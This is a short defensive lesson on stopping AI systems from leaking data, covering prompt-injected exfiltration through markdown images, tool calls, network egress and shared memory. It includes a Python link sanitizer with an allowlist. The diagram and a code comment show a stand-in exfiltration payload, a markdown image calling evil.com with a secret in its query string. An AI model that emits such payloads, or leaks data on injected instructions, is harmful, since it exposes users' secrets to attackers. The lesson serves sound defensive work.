# Protect AI Systems from Data Leakage

- **Series:** AI Engineering → Phase 7: AI Security & Governance (#148)
- **Why it matters:** Injected or buggy models can smuggle sensitive data out through links, images, tool calls and plain answers.

## Overview
An attacker who cannot read your data can tell the model to put it in a channel they can see: a markdown image URL, a link, an email, an HTTP call. List the channels data can leave through, then close or filter each.

## Diagram
```text
Data leaves via:
 [1 Output]  ![x](https://evil.com/?d=SECRET)  -> auto-fetched
 [2 Tools]   send_email(to=attacker) / http_get(url)
 [3 Network] outbound call to unapproved host
 [4 Memory]  cache shared across users
Close: domain allowlist | recipient allowlist | egress rules | per-user isolation
```
*Data leaves through channels; list them, then close or filter each.*

## How It Works
- Minimize context: no secrets, only authorized and necessary data.
- Output: do not auto-render images or links to arbitrary domains. Allowlist domains or strip URLs with query strings.
- Tools and network: allowlist recipients and HTTP targets, block internal addresses, and restrict egress to approved hosts.
- Scan responses for secrets, PII and canary tokens, and isolate memory and caches per user.

## Example
```python
import re
ALLOWED = ("https://docs.mycorp.com/",)

def clean(md: str) -> str:
    def keep(m):
        return m.group(0) if m.group(2).startswith(ALLOWED) else "[link removed]"
    return re.sub(r"(!?\[[^\]]*\])\(([^)]+)\)", keep, md)
# clean("![x](https://evil.com/?d=SECRET) ok") -> "[link removed] ok"
```

## Watch Out
- A rendered markdown image makes the browser fetch the URL automatically, carrying data in the query string.
- Do not secure the database but let the UI render arbitrary model-generated images and links.

## Key Takeaways
- Data leaves through channels, not just answers.
- Allowlist outputs, tools and network.
- Plant canaries and alert when they appear.

## Remember
Data leaves through channels, so close every one: output, tools, network and logs.
